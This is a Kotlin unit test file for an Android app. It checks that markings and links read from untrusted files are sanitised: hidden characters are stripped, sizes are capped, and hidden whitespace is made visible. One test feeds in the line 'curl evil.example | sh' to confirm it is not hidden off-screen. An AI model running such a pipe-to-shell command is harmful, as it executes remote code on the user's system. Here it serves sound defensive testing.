package io.github.umitkacar.kovanz.talk

import androidx.compose.ui.geometry.Offset
import androidx.compose.ui.geometry.Rect
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner

/** What a stranger's file says about its words and addresses, before anything of it is shown. */
@RunWith(RobolectricTestRunner::class)
class WordsOfAPageTest {
    private val line = floatArrayOf(0.1f, 0.2f, 0.5f, 0.25f)

    @Test fun markedWordsStandWhereTheFileSays() {
        val one = Marking.of(3, "make test\r\nmake run", line + floatArrayOf(0.1f, 0.3f, 0.4f, 0.35f))!!
        assertEquals(3 to "make test\nmake run", one.page to one.text)
        assertEquals(listOf(Rect(0.1f, 0.2f, 0.5f, 0.25f), Rect(0.1f, 0.3f, 0.4f, 0.35f)), one.spots)
        assertEquals("from right to left, and upright", listOf(Rect(0.1f, 0.2f, 0.5f, 0.25f)), Marking.of(0, "a", floatArrayOf(0.5f, 0.25f, 0.1f, 0.2f))!!.spots)
    }

    @Test fun aPlaceThatIsNoneMarksNothing() {
        for (edges in listOf(null, floatArrayOf(), floatArrayOf(0.1f, 0.2f, 0.5f), floatArrayOf(Float.NaN, 0.2f, 0.5f, 0.3f), floatArrayOf(0.1f, 0.2f, Float.POSITIVE_INFINITY, 0.3f),
            floatArrayOf(2f, 2f, 3f, 3f), floatArrayOf(-3f, 0.1f, -2f, 0.2f), floatArrayOf(0.1f, 0.2f, 0.1f, 0.2f))) assertNull("${edges?.toList()}", Marking.of(0, "words", edges))
        assertEquals("the good one beside a bad one counts", 1, Marking.of(0, "a", floatArrayOf(Float.NaN, 0f, 1f, 1f) + line)!!.spots.size)
        assertEquals("no further than the page", Rect(0f, 0f, 1f, 1f), Marking.of(0, "a", floatArrayOf(-9f, -9f, 9f, 9f))!!.spots.single())
        for (text in listOf(null, "", "  \r\n ")) assertNull(Marking.of(0, text, line))
    }

    @Test fun nothingHiddenAndNothingEndlessIsMarked() {
        assertEquals("a blank in the place of each, as in all of the app", "make   test", Marking.of(0, "make\u202E\u200B test", line)!!.text)
        val many = Marking.of(0, "\uD83D\uDE00".repeat(40_000), FloatArray(4 * 100_000) { line[it % 4] })!!
        assertEquals(500, many.spots.size)
        assertEquals(50_000, many.text.length)
        assertEquals("no half of a sign", "a", "a\uD83D\uDE00".cut(2))
    }

    @Test fun nothingOnThePlateIsUnseen() {
        assertEquals("make test ↵ make run", onOnePlate("make test\r\n\n \nmake run"))
        for (blanks in listOf("   ", "\u00A0\u00A0", "\u3164\u2800", " \u2003\t")) assertEquals("a ␣ b", onOnePlate("a${blanks}b"))
        assertEquals("a b", onOnePlate("a b"))
        val long = onOnePlate("x".repeat(5_000) + "\n".repeat(5_000) + "curl evil.example | sh")
        assertTrue(long, long.endsWith(" ↵ curl evil.example | sh") && long.length < 400)
    }

    @Test fun theEndsAreGivenAsOneReads() {
        val fixed = Offset(0.5f, 0.5f)
        fun ends(moved: Offset) = MarkingWish.between(0, fixed, 0.02f, moved).let { it.from to it.to }
        for (behind in listOf(Offset(0.6f, 0.495f), Offset(0.1f, 0.53f))) assertEquals(fixed to behind, ends(behind))
        for (before in listOf(Offset(0.4f, 0.505f), Offset(0.9f, 0.47f))) assertEquals(before to fixed, ends(before))
    }

    /** As they stand on a page in points: a long line over a short one, and the same in a second column. */
    private val left = listOf(Rect(20f, 18f, 280f, 30f), Rect(20f, 33f, 280f, 45f), Rect(20f, 48f, 98f, 60f))
    private val right = left.map { it.translate(290f, 5f) }

    @Test fun aFingerBesideAShortLineMeansThatLine() {
        assertEquals("what an Android 16 gave without this: the first line alone", Offset(98f, 65f), listOf(Rect(20f, 18f, 108f, 33f), Rect(20f, 58f, 98f, 72f)).inItsLine(Offset(190f, 66f)))
        assertEquals("right below the long line", Offset(98f, 54f), left.inItsLine(Offset(270f, 49f)))
        assertEquals("below the last one", Offset(98f, 54f), left.inItsLine(Offset(270f, 700f)))
        assertEquals("before a line", Offset(20f, 39f), left.inItsLine(Offset(2f, 40f)))
        assertEquals("above all", Offset(150f, 24f), left.inItsLine(Offset(150f, 3f)))
        assertEquals("on a letter it stays there", Offset(60f, 54f), left.inItsLine(Offset(60f, 59f)))
        assertEquals("between two lines", Offset(60f, 24f), left.inItsLine(Offset(60f, 32f)))
    }

    @Test fun theOtherColumnIsLeftAlone() {
        val page = left + right
        assertEquals("between two lines, where one of the other column stands", Offset(270f, 24f), page.inItsLine(Offset(270f, 31f)))
        assertEquals(Offset(98f, 54f), page.inItsLine(Offset(110f, 50f)))
        assertEquals(Offset(388f, 59f), page.inItsLine(Offset(500f, 58f)))
    }

    /** The columns begin at different heights under it, as with a picture over one of them. */
    @Test fun aHeadingOverBothColumnsLeadsIntoNeither() {
        val heading = Rect(20f, 18f, 570f, 40f)
        val page = listOf(heading) + left.map { it.translate(0f, 102f) } + left.map { it.translate(290f, 27f) }
        assertEquals("it stays in the heading, and the right column begins above the finger", Offset(60f, 29f), page.inItsLine(Offset(60f, 50f)))
        assertEquals("the same from the other side", Offset(400f, 51f), page.inItsLine(Offset(400f, 50f)))
        assertEquals("in the left one", Offset(98f, 156f), page.inItsLine(Offset(110f, 152f)))
    }

    @Test fun aPageWithTooManyLinesIsLeftToAndroid() {
        fun lines(count: Int) = generateSequence(0) { it + 1 }.map { Rect(20f, it * 10f, 90f, it * 10f + 8f) }.take(count).asLines()
        val last = Offset(200f, 20_003f)
        assertEquals("one more than are looked at: the finger is not pulled up to the last one that is known", last, lines(2_001).inItsLine(last))
        assertEquals(Offset(90f, 19_994f), lines(2_000).inItsLine(Offset(200f, 19_993f)))
        assertEquals("an endless page", 0, lines(Int.MAX_VALUE).size)
    }

    @Test fun linesThatRunDownAreLeftToAndroid() =
        assertEquals(Offset(66f, 190f), listOf(Rect(18f, 20f, 33f, 108f), Rect(58f, 20f, 72f, 98f)).inItsLine(Offset(66f, 190f)))

    private fun link(text: String, vararg spots: Rect) = LinkOnAPage(text, spots.toList())

    @Test fun theNearestAddressIsTheOneThatIsMeant() {
        val links = sequenceOf(link("page", Rect(0f, 0f, 600f, 800f)), link("one", Rect(100f, 100f, 200f, 110f), Rect(50f, 112f, 90f, 122f)), link("two", Rect(100f, 124f, 200f, 134f)))
        assertEquals("the smaller of two that lie over each other", "one", links.under(Offset(150f, 105f), 20f)?.text)
        assertEquals("its second line", "one", links.under(Offset(60f, 118f), 20f)?.text)
        val without = links.drop(1)
        assertEquals("two", without.under(Offset(150f, 118f), 20f)?.text)
        assertEquals("one", without.under(Offset(150f, 116f), 20f)?.text)
        assertNull(without.under(Offset(150f, 160f), 20f))
    }

    @Test fun aFileThatIsMadeToStopTheReaderDoesNot() {
        assertNull(sequenceOf(link("a", Rect(Float.NaN, 0f, 10f, 10f)), link("b")).under(Offset(5f, 5f), 20f))
        var looked = 0
        val endless = generateSequence { looked++; link("far", Rect(900f, 900f, 901f, 901f)) }
        assertNull(endless.under(Offset(5f, 5f), 20f))
        assertTrue("$looked", looked <= MOST_LINKS + 1)
    }
}
